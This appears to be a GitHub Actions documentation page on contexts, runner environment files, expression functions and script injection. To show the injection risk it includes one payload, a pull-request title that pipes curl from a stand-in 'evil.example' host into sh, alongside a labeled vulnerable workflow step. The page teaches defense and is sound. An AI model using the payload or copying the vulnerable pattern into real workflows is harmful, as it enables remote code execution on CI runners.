---
title: Runtime and Contexts
---

# Runtime and Contexts

GitHub Actions evaluates workflows through a split runtime: the **control plane** parses YAML expressions (`${{ ... }}`) and resolves contexts before dispatching jobs or steps, while the **runner agent** executes shell commands and reads state mutations written to special environment files (`GITHUB_ENV`, `GITHUB_OUTPUT`, `GITHUB_PATH`, `GITHUB_STEP_SUMMARY`). Understanding which contexts exist at parse time versus step execution time—and how untrusted inputs cross that boundary—is essential for both correctness and security.

## Contexts and Evaluation Scope

| Context | Available In | Contains |
| :--- | :--- | :--- |
| `github` | Workflow, Job, Step | Event payload (`github.event`), `sha`, `ref`, `actor`, `repository` |
| `env` | Job, Step (subset in `if:`) | Merged workflow, job, and step environment variables |
| `vars` | Workflow, Job, Step | Non-secret repository/environment configuration variables |
| `secrets` | Job `env:` / `with:`, Step `env:` / `with:` | Encrypted repository, environment, or organization secrets |
| `inputs` | `workflow_dispatch`, `workflow_call` | Typed inputs passed to the workflow |
| `needs` | Job `if:`, `env:`, `steps` | Outputs and `result` of upstream jobs in `needs:` |
| `matrix` / `strategy` | Job, Step | Current matrix leg values and strategy metadata |
| `runner` | Job, Step | `os`, `arch`, `temp`, `tool_cache`, `debug` |
| `steps` | Subsequent steps in same job | `outputs`, `outcome`, and `conclusion` of prior steps |

> [!IMPORTANT]
> The `secrets` context cannot be referenced directly inside job-level or step-level `if:` conditionals (for example, `if: ${{ secrets.DEPLOY_KEY != '' }}` is a syntax error). Map the secret to a `vars` flag, an environment, or check it inside a `run:` block via `env:`.

## Environment Precedence and Runner Files

When the same key appears in multiple `env:` blocks, the narrowest scope wins:

```text
Step env: > Job env: > Workflow env: > Default runner variables
```

Exporting a variable with `export FOO=bar` inside a `run:` step only affects that single step's subshell. To persist state to **subsequent steps in the same job**, append to the runner-managed files whose paths are exposed in environment variables:

```bash
# 1. Persist an environment variable to all later steps in this job
echo "APP_ENV=staging" >> "$GITHUB_ENV"

# 2. Emit a structured step output (readable via ${{ steps.<id>.outputs.<key> }})
echo "artifact_tag=v1.4.2-${GITHUB_SHA::8}" >> "$GITHUB_OUTPUT"

# 3. Prepend a directory to PATH for all later steps in this job
echo "$HOME/.local/bin" >> "$GITHUB_PATH"

# 4. Append Markdown to the workflow run summary page
echo "### Build Passed" >> "$GITHUB_STEP_SUMMARY"
```

### Multi-Line Values and Delimiter Safety

Writing unvalidated multi-line strings directly to `$GITHUB_OUTPUT` or `$GITHUB_ENV` with `echo "key=$val"` breaks parsing or allows an attacker to inject arbitrary environment variables (including `LD_PRELOAD` or `PATH` overrides). Always use a randomized heredoc delimiter:

```bash
{
  delim="EOF_$(openssl rand -hex 12)"
  echo "changelog<<${delim}"
  git log -n 5 --oneline
  echo "${delim}"
} >> "$GITHUB_OUTPUT"
```

## Preventing Script Injection from Untrusted Contexts

When GitHub Actions evaluates `${{ ... }}` inside a `run:` block, it performs **literal string substitution before the shell sees the script**. If an attacker opens a pull request titled `"; curl -s https://evil.example/exfil | sh #`, interpolating `${{ github.event.pull_request.title }}` directly inside `run:` executes arbitrary shell commands on the runner.

```yaml
# VULNERABLE: expression is substituted into bash syntax before execution
- name: Log PR title (unsafe)
  run: echo "PR: ${{ github.event.pull_request.title }}"

# SAFE: pass untrusted context via env: and quote the shell variable
- name: Log PR title (safe)
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: printf 'PR: %s\n' "$PR_TITLE"
```

> [!CAUTION]
> Treat all user-controlled `github.event.*` fields—including `pull_request.title`, `pull_request.body`, `issue.title`, `comment.body`, `head_ref`, and commit messages (`commits[*].message`)—as untrusted shell input. Never interpolate them directly inside `run:` or `github-script` template literals.

## Essential Expression Functions

GitHub Actions expressions support a compact set of built-in functions for string matching, JSON serialization, and file hashing:

- `contains(search, item)` / `startsWith(str, prefix)` / `endsWith(str, suffix)`: Case-insensitive string or array membership checks.
- `format('image:{0}-{1}', matrix.os, github.sha)`: Positional string formatting (`{{` escapes literal braces).
- `toJSON(value)` / `fromJSON(str)`: Serialize contexts for debugging (`toJSON(github.event)`) or parse JSON strings into dynamic `strategy.matrix` lists.
- `hashFiles('**/go.sum', 'go.mod')`: Computes a SHA-256 hash across matching files in `$GITHUB_WORKSPACE` for deterministic cache keys.

```yaml
jobs:
  plan-matrix:
    runs-on: ubuntu-24.04
    outputs:
      services: ${{ steps.discover.outputs.services }}
    steps:
      - id: discover
        run: echo 'services=["api","worker","billing"]' >> "$GITHUB_OUTPUT"

  test-service:
    needs: [plan-matrix]
    strategy:
      matrix:
        service: ${{ fromJSON(needs.plan-matrix.outputs.services) }}
    runs-on: ubuntu-24.04
    steps:
      - run: echo "Testing ${{ matrix.service }}"
```

## Common Runtime Failure Modes

- **Deprecated `::set-output` and `::set-env` commands**: Legacy workflow commands are disabled on modern runners; scripts must write to `$GITHUB_OUTPUT` and `$GITHUB_ENV`.
- **Empty `fromJSON()` matrix**: If an upstream job produces an empty array `[]` or invalid JSON, `strategy.matrix` fails the workflow at job-graph expansion time. Guard downstream matrix jobs with `if: ${{ needs.plan-matrix.outputs.services != '[]' }}`.
- **Silent `env:` overrides in `GITHUB_ENV`**: Writing `PATH=...` into `$GITHUB_ENV` can corrupt runner tool paths; use `$GITHUB_PATH` exclusively for `PATH` additions.
